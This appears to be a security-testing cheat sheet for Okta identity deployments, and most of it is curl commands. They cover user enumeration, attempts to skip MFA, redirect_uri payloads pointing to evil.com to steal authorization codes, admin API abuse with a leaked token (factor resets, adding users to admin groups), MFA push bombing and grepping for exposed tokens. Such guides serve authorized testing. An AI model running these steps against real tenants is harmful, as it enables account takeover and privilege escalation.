# Okta Security Testing

## Detection

```bash
# Detect Okta deployment
curl -s "https://target.com/.well-known/openid-configuration" | python3 -m json.tool
curl -s "https://target.okta.com/.well-known/openid-configuration"

# Find Okta tenant URL
# Check response headers on login redirects
curl -si "https://target.com/login" | grep -i "okta\|okta.com\|oktacdn"

# DNS recon for Okta
host -t CNAME login.target.com  # May resolve to *.okta.com
```

## User Enumeration

```bash
# Okta user enumeration via /api/v1/users (admin API)
curl -s "https://target.okta.com/api/v1/users?search=profile.email+sw+%22user%40%22" \
  -H "Authorization: SSWS API_TOKEN"

# Username enumeration via primary auth endpoint
# Valid user: HTTP 401 with "Authentication failed"
# Invalid user: HTTP 401 with "There is no account with the Username"
curl -s -X POST "https://target.okta.com/api/v1/authn" \
  -H "Content-Type: application/json" \
  -d '{"username":"user@target.com","password":"wrong_password"}'

# Okta forgot password endpoint (rate limited but different errors)
curl -s -X POST "https://target.okta.com/api/v1/users/user@target.com/credentials/forgot_password"
```

## MFA Bypass Techniques

### Factor Downgrade
```bash
# Request primary auth
curl -X POST "https://target.okta.com/api/v1/authn" \
  -d '{"username":"user@target.com","password":"password"}'
# Response includes stateToken

# Try skipping MFA step by going directly to session creation
curl -X POST "https://target.okta.com/api/v1/sessions" \
  -H "Content-Type: application/json" \
  -d '{"sessionToken":"STATE_TOKEN"}'

# Try deactivating factor via API (requires admin or improper authz check)
curl -X DELETE "https://target.okta.com/api/v1/users/USER_ID/factors/FACTOR_ID" \
  -H "Authorization: SSWS API_TOKEN"
```

### TOTP Reset Timing Attack
- Request factor reset as target user
- If reset link delivered by email, check if link is guessable (UUID entropy)
- If reset works without additional verification: account takeover

## OAuth/OIDC Vulnerabilities

### Redirect URI Manipulation
```bash
# Original OAuth flow
GET /oauth2/default/v1/authorize?client_id=CLIENT_ID&redirect_uri=https://app.target.com/callback&response_type=code&scope=openid

# Try different redirect_uri values
redirect_uri=https://evil.com
redirect_uri=https://app.target.com.evil.com
redirect_uri=https://app.target.com/callback%40evil.com
redirect_uri=https://app.target.com/callback/../../../evil.com
```

### Token Leakage
```bash
# Check if access token is in URL (authorization code flow misconfiguration)
response_type=token  # Instead of code — implicit flow enabled?
response_type=id_token+token  # Hybrid flow

# Check if Okta OIDC tokens contain sensitive claims
echo "eyJhbGc..." | base64 -d  # Decode JWT payload
```

### State Parameter CSRF
```bash
# Test if state parameter is validated
# 1. Start OAuth flow, capture state parameter
# 2. Use a different state value in callback
# 3. Check if authorization succeeds anyway
```

## Admin API Testing

```bash
# If you have an Okta API token (from secrets in JS/config):

# List all users
curl "https://target.okta.com/api/v1/users?limit=200" \
  -H "Authorization: SSWS TOKEN"

# List all applications
curl "https://target.okta.com/api/v1/apps?limit=200" \
  -H "Authorization: SSWS TOKEN"

# List admin groups
curl "https://target.okta.com/api/v1/groups?q=admin" \
  -H "Authorization: SSWS TOKEN"

# Get specific user details
curl "https://target.okta.com/api/v1/users/USER_EMAIL" \
  -H "Authorization: SSWS TOKEN"

# Reset MFA for a user (admin privilege required)
curl -X POST "https://target.okta.com/api/v1/users/USER_ID/lifecycle/reset_factors" \
  -H "Authorization: SSWS TOKEN"

# Add user to privileged group (priv esc if admin API key exposed)
curl -X PUT "https://target.okta.com/api/v1/groups/GROUP_ID/users/USER_ID" \
  -H "Authorization: SSWS TOKEN"
```

## Phishing-Resistant MFA Bypass

### Push Notification Fatigue (MFA Bombing)
- Not a traditional bypass but a social engineering vector
- Automated rapid push requests → user accidentally approves
- Reportable if program includes social engineering in scope

### Recovery Factor Abuse
```bash
# Check if security questions are enabled as recovery factor
# If so: guess common answers for known users
# Common answers: birth year, city name, pet names from OSINT

# Recovery phone SMS
# Check if phone can be changed without MFA verification
```

## Session Hijacking

```bash
# If you get a valid Okta session cookie (DT cookie)
curl "https://target.okta.com/api/v1/sessions/me" \
  -H "Cookie: DT=DTCOOKIE_VALUE"

# Session fixation test
# 1. Create account, get session
# 2. Log out
# 3. Attempt to use old session cookie
# 4. Check if Okta invalidated it properly
```

## Common Okta Vulnerabilities (High Impact)

| Vulnerability | Severity | Impact |
|--------------|----------|--------|
| API token exposed in JS | Critical | Full admin access |
| Redirect URI wildcard | High | Authorization code theft |
| MFA bypass via factor deactivation | Critical | Account takeover |
| User enumeration | Low-Medium | Targeted attacks |
| Weak security questions | Medium | Account recovery bypass |
| State CSRF in OAuth | Medium | Account linking attack |
| Okta verify app bypass | High | MFA bypass |

## Tools

```bash
# OktaEnum - user enumeration
python3 OktaEnum.py -t target.okta.com -f emails.txt

# Check for exposed Okta API tokens
grep -r "SSWS " ./js-files/
grep -r "okta" ./config-files/ | grep -i "token\|key\|secret"
```
